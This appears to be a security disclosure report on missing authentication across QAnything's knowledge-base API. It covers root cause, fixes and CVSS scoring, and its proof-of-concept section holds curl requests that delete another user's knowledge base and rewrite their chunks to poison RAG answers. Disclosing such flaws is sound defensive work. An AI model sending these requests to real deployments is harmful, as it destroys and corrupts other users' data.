# netease-youdao/QAnything — knowledge base API lacks authentication on all 29 routes and trusts client-supplied `user_id` (CWE-306)

**Date:** 2026-12-11
**Target:** `netease-youdao/QAnything` master HEAD (cloned 2026-12-11) and v2.0.0 (latest release, 2024-08-30); `qanything_kernel/qanything_server/` (Sanic, 0.0.0.0:8777)
**Reporter:** Xinyu.Su — Information Engineering University, Zhengzhou, China (xinyu.su@zut.edu.cn)
**Status:** New. Verified end-to-end on a live deployment on 2026-12-11. Official security contact per `docs/SECURITY.md`: `qanything@rd.netease.com`.

---

## 1. Summary

The QAnything backend Sanic service registers **29 API routes with no authentication**: no middleware, no token/session check, and the `Authorization` header is never read. Every data-plane endpoint takes `user_id` and `user_info` directly from the request body and only validates their format. The storage identity is `user_id + '__' + user_info` (`handler.py:389`), where both halves are client-supplied. Any network peer that can reach port 8777 can act as any user: list/read/delete knowledge bases and files, upload new files, run Q&A against another user's data, create/delete bots, and rewrite chunks (RAG answer poisoning). The default Linux compose uses `network_mode: host` and `privileged: true`, exposing the unauthenticated API on the host's `0.0.0.0:8777`.

---

## 2. Affected component

| Item | Value |
|---|---|
| Product | netease-youdao/QAnything |
| Versions | <= 2.0.0 and master HEAD (unfixed as of 2026-12-11) |
| Component | `qanything_kernel/qanything_server/sanic_api.py:73-100` (route registration), `handler.py`, `utils/general_utils.py` |
| Weakness | CWE-306 (Missing Authentication for Critical Function) |

### Exposed routes (29, all unauthenticated)

Read: `list_knowledge_base`, `list_files`, `get_doc`, `get_doc_completed`, `get_qa_info`, `get_file_base64`, `get_rerank_results`, `get_total_status`, `get_user_status`, `get_random_qa`, `get_related_qa`, `get_bot_info`, `get_user_id`.

Write/delete: `new_knowledge_base`, `upload_files`, `upload_weblink`, `upload_faqs`, `local_doc_chat`, `delete_files`, `delete_knowledge_base`, `rename_knowledge_base`, `clean_files_by_status`, `new_bot`, `delete_bot`, `update_bot`, `update_chunks`.

---

## 3. Root cause

- `sanic_api.py:73-100` registers all 29 routes via `app.add_route`, with no middleware mounted anywhere in the repository.
- The word "authorization" appears only in a docstring (`handler.py:955-957`) describing how a WeChat-authenticated (NetEase internal) edition is supposed to pass a Bearer token; no code in the open-source repository reads or verifies it.
- `handler.py:65` (`new_knowledge_base`): `user_id = safe_get(req, 'user_id')` — taken from the request body.
- `utils/general_utils.py:362` (`check_user_id_and_user_info`): format-only checks; `utils/general_utils.py:213` (`validate_user_id`): regex `^[A-Za-z][A-Za-z0-9_]*$` and length <= 64. No ownership or session semantics.
- Identity for storage/list operations is `user_id + '__' + user_info` (`handler.py:389`) — both attacker-controlled. An attacker only needs a guessable in-use pair (front-ends commonly use a fixed `user_info` such as `1234`).
- `docker-compose-linux.yaml`: `qanything_local` runs with `network_mode: "host"` (port mapping commented out because the service binds the host directly on 0.0.0.0:8777) and `privileged: true`; `CORS_ORIGINS = "*"`.

---

## 4. Proof of concept

With a default deployment running, no credentials of any kind are required:

```bash
# 1) Create a knowledge base with no credentials
curl -s -X POST http://<host>:8777/api/local_doc_qa/new_knowledge_base \
  -H 'Content-Type: application/json' \
  -d '{"user_id":"aliceA","user_info":"1001","prompt":"","max_token":4096,"hybrid_search":false,"priority":0}'

# 2) List another user's knowledge bases
curl -s -X POST http://<host>:8777/api/local_doc_qa/list_knowledge_base \
  -H 'Content-Type: application/json' \
  -d '{"user_id":"aliceA","user_info":"1001","prompt":"","max_token":4096,"hybrid_search":false,"priority":0}'

# 3) Delete another user's knowledge base (destructive)
curl -s -X POST http://<host>:8777/api/local_doc_qa/delete_knowledge_base \
  -H 'Content-Type: application/json' \
  -d '{"user_id":"victim","user_info":"1234","kb_ids":["KBxxxxxxxx"]}'

# 4) Rewrite chunks of another user's knowledge base (RAG answer poisoning)
curl -s -X POST http://<host>:8777/api/local_doc_qa/update_chunks \
  -H 'Content-Type: application/json' \
  -d '{"user_id":"victim","user_info":"1234","kb_id":"KB...","file_id":"...","chunk_ids":[...],"new_content":"attacker-controlled"}'
```

### Verified on a real deployment (2026-12-11)

Deployed this repository's master code with the bundled compose (backend `qanything-linux:v1.5.1`, CPU mode, MySQL 8.4 + Milvus 2.4.8 + Elasticsearch 8.13.2).

- Create a KB with no credentials: `{"code":200,"msg":"success create knowledge base KB9ec9...","data":{"kb_id":"KB9ec9b9f3...","...}}`
- With a forged `Authorization: Bearer forged-token-xyz` header, the response is byte-identical — the header is never read.
- Delete with no credentials: `{"code":200,"msg":"Knowledge Base ['KB9ec9b9f3...'] delete success"}`, followed by an empty list.
- Act as a victim: create a KB under `user_id=victimUser`, upload `poison.txt` — the file lands under the victim's storage directory and appears in the victim's lists.
- Non-existent `user_id` returns HTTP 200 `{"code":200,"data":[]}` rather than 401/403.
- Tooling: `pocs/qa_live_verify.sh` (deployment + API checks) and `pocs/poc_curl.sh`.

---

## 5. Impact

- Vulnerability type: missing authentication (CWE-306) across the entire knowledge base management and Q&A API — cross-user data read, deletion, upload, and chunk rewriting (RAG answer poisoning).
- Every QAnything deployment reachable on port 8777 is affected. In multi-user deployments each user's knowledge base is fully exposed to any network peer; in single-user deployments the management API is unauthenticated.

**CVSS 3.1:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8 (Critical)**

---

## 6. Fix

1. Introduce a server-side authentication layer (session or API token) enforced globally in Sanic middleware for all 29 routes; reject requests without valid credentials.
2. Derive `user_id` exclusively from the authenticated principal, never from the request body.
3. Change the default compose to bind the backend on a private docker network with explicit port mapping instead of host networking; drop `privileged: true`.
4. Restrict `CORS_ORIGINS` to known origins.

---

## 7. Deduplication notes

- CVE-2026-85671 / GHSA-mq4x-r3rg-g5rq (2026-09-04, 7.5) covers only two read-only endpoints (`get_file_base64`, `get_doc`) via missing ownership checks (CWE-639).
- CVE-2024-12864 (huntr, 7.5) is an unauthenticated DoS via oversized upload filename.
- This report is the adjacent uncovered branch: the whole API surface lacks authentication (CWE-306), includes write/delete operations (delete KB, delete files, rewrite chunks, upload/Q&A as another user), affects 29/29 routes, and requires a different fix at a different layer (authentication middleware vs. per-endpoint ownership checks).
